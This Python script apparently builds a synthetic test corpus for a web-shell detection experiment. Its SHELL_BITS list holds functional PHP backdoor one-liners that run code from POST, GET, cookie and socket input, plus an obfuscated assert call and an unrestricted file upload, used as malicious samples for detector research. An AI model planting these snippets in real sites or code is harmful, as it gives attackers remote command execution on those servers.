"""Create a small synthetic corpus so the pipeline can be checked end to end.

It writes data/raw/<source>/ trees that imitate three benign CMS repositories and
three web-shell collections. No real web shells and no network are involved.
Use it to confirm the scripts run before spending time on the real corpora.
"""
import random, shutil, sys
from pathlib import Path
sys.path.insert(0, str(Path(__file__).resolve().parent))
from common import DATA, log

# --- SELFTEST_GUARD -----------------------------------------------------------
# This script builds a tiny synthetic corpus and used to rmtree data/raw first,
# which silently destroys a real 484 MB clone that cannot be re-fetched quickly
# and whose provenance (the .git dir) is already gone. It now refuses unless the
# caller is explicit.
def _guard_raw(raw):
    import sys
    if not raw.exists():
        return
    real = [p for p in raw.iterdir() if p.is_dir()]
    if not real:
        return
    if "--i-know-this-deletes-my-corpus" not in sys.argv:
        sys.exit(
            f"refusing to run: {raw} already holds {len(real)} source directories.\n"
            "selftest replaces data/raw with a synthetic corpus. If that is really\n"
            "what you want, re-run with --i-know-this-deletes-my-corpus, or point\n"
            "the kit at a scratch copy instead."
        )
# ------------------------------------------------------------------------------


BENIGN_BITS = [
    "function {n}_get_option($key, $default = null) {{\n    global $wpdb;\n    $row = $wpdb->get_row($wpdb->prepare(\"SELECT v FROM opts WHERE k = %s\", $key));\n    return $row ? $row->v : $default;\n}}",
    "class {N}Renderer implements RendererInterface {{\n    protected $twig;\n    public function __construct($twig) {{ $this->twig = $twig; }}\n    public function render($tpl, array $vars = []) {{ return $this->twig->render($tpl, $vars); }}\n}}",
    "foreach ($items as $i => $item) {{\n    if (empty($item['title'])) {{ continue; }}\n    $out[] = sprintf('<li class=\"%s\">%s</li>', esc_attr($item['class']), esc_html($item['title']));\n}}",
    "define('{N}_VERSION', '6.4.2');\ndefine('{N}_PATH', dirname(__FILE__));\nrequire_once {N}_PATH . '/includes/bootstrap.php';",
    "function {n}_sanitize_slug($s) {{\n    $s = strtolower(trim($s));\n    $s = preg_replace('/[^a-z0-9-]+/', '-', $s);\n    return trim($s, '-');\n}}",
    "// Password hashing helper, a known structural false positive for web-shell detectors.\nfunction {n}_hash($p) {{ return password_hash($p, PASSWORD_BCRYPT, ['cost' => 12]); }}\nfunction {n}_verify($p, $h) {{ return password_verify($p, $h); }}",
]
SHELL_BITS = [
    "if(isset($_POST['{k}'])){{ @eval(base64_decode($_POST['{k}'])); }}",
    "$c = $_REQUEST['cmd']; if($c){{ @system($c); }}",
    "@preg_replace('/.*/e', $_GET['{k}'], '');",
    "$f = $_FILES['u']; @move_uploaded_file($f['tmp_name'], './'.$f['name']); echo 'ok';",
    "$s = @fsockopen($_GET['h'], (int)$_GET['p']); while(!feof($s)){{ @passthru(fgets($s)); }}",
    "echo @shell_exec(@gzinflate(@base64_decode($_COOKIE['{k}'])));",
    "$x='ass'.'ert'; @$x($_POST['{k}']);",
]


def make_benign(path: Path, rng, n_bits):
    name = path.stem.replace("-", "_")
    body = "\n\n".join(rng.choice(BENIGN_BITS).format(n=name, N=name.capitalize())
                       for _ in range(n_bits))
    path.write_text(f"<?php\n/* {path.name} - generated for a pipeline self-test */\n\n{body}\n")


def make_shell(path: Path, rng, n_bits):
    body = "\n".join(rng.choice(SHELL_BITS).format(k=f"k{rng.randrange(999)}")
                     for _ in range(n_bits))
    path.write_text(f"<?php\n{body}\n?>\n")


def main():
    rng = random.Random(7)
    raw = DATA / "raw"
    if raw.exists():
        _guard_raw(raw)
        shutil.rmtree(raw)

    # Benign: three independent CMS repositories.
    for source_id, n in [("benign_wordpress", 220), ("benign_joomla", 200), ("benign_drupal", 200)]:
        d = raw / source_id / "lib"
        d.mkdir(parents=True, exist_ok=True)
        for i in range(n):
            make_benign(d / f"{source_id.split('_')[1]}-{i:04d}.php", rng,
                        rng.choice([4, 8, 14, 30, 60, 110]))
        log(f"  {source_id}: {n} files")

    # Malicious: one aggregate collection with sub-collections, plus one independent repo.
    # The sub-collection names match the real tennc/webshell layout the split plan expects.
    tennc = {"php": 60, "jsp": 40, "asp": 25,                      # -> train
             "138shell": 22, "fuzzdb-webshell": 20,                # -> calib
             "net-friend": 25, "caidao-shell": 20}                 # -> test
    for sub, n in tennc.items():
        d = raw / "shell_tennc" / sub
        d.mkdir(parents=True, exist_ok=True)
        for i in range(n):
            make_shell(d / f"{sub}-{i:04d}.php", rng, rng.randint(2, 6))
        log(f"  shell_tennc/{sub}: {n} files")
    d = raw / "shell_johntroony"
    d.mkdir(parents=True, exist_ok=True)
    for i in range(40):
        make_shell(d / f"jt-{i:04d}.php", rng, rng.randint(2, 6))
    log("  shell_johntroony: 40 files")

    log(f"\nsynthetic corpus written to {raw}")
    log("now run:")
    log("  python3 scripts/02_build_dataset.py --sample-cap 400")
    log("  python3 scripts/03_make_dilution_set.py --per-ratio 40 --min-host-bytes 4000")
    log("  python3 scripts/04_run_experiment.py --seeds 2 --tag selftest")
    log("  python3 scripts/05_bundle_results.py --tag selftest")


if __name__ == "__main__":
    main()
